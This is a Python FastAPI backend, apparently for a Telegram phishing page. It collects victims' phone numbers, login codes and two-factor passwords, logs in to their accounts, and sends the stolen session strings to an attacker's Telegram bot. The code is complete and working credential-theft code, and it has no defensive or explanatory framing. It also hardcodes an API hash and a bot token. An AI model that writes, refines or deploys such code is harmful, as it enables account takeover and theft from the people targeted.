import os
from fastapi import FastAPI, Form
from fastapi.middleware.cors import CORSMiddleware
import requests
from telethon import TelegramClient
from telethon.sessions import StringSession

app = FastAPI()

# Разрешаем запросы отовсюду
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# ТВОИ ДАННЫЕ
API_ID = 37405327
API_HASH = "4d415e48b88baec3956776a563951213"
BOT_TOKEN = "8221318531:AAGJUhswG6G1HIKhZXMxgeKX5ccAVAOXnNA"
CHAT_ID = "9008389826"

sessions = {}

def send_bot(text):
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": CHAT_ID, "text": text}
        )
    except Exception:
        pass

@app.post("/send_code")
async def send_code(phone: str = Form(...)):
    try:
        client = TelegramClient(StringSession(), API_ID, API_HASH)
        await client.connect()
        result = await client.send_code_request(phone)
        sessions[phone] = {"client": client, "hash": result.phone_code_hash}
        send_bot(f"🔴 НОМЕР: {phone}")
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

@app.post("/verify_code")
async def verify_code(phone: str = Form(...), code: str = Form(...)):
    try:
        if phone not in sessions:
            return {"status": "error", "message": "Нет сессии"}
        client = sessions[phone]["client"]
        hash_str = sessions[phone]["hash"]
        try:
            await client.sign_in(phone, code, phone_code_hash=hash_str)
        except Exception as e:
            if "password" in str(e).lower() or "2FA" in str(e).lower():
                send_bot(f"🟡 НОМЕР: {phone}\n🔑 КОД: {code}\nТребуется 2FA пароль.")
                return {"status": "2fa"}
            else:
                raise e
        session_str = client.session.save()
        send_bot(f"🟢 УСПЕХ! {phone}\n\nСессия:\n`{session_str}`")
        await client.disconnect()
        del sessions[phone]
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

@app.post("/verify_pass")
async def verify_pass(phone: str = Form(...), password: str = Form(...)):
    try:
        if phone not in sessions:
            return {"status": "error", "message": "Нет сессии"}
        client = sessions[phone]["client"]
        await client.sign_in(password=password)
        session_str = client.session.save()
        send_bot(f"🟢 УСПЕХ (2FA)! {phone}\n\nСессия:\n`{session_str}`")
        await client.disconnect()
        del sessions[phone]
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}
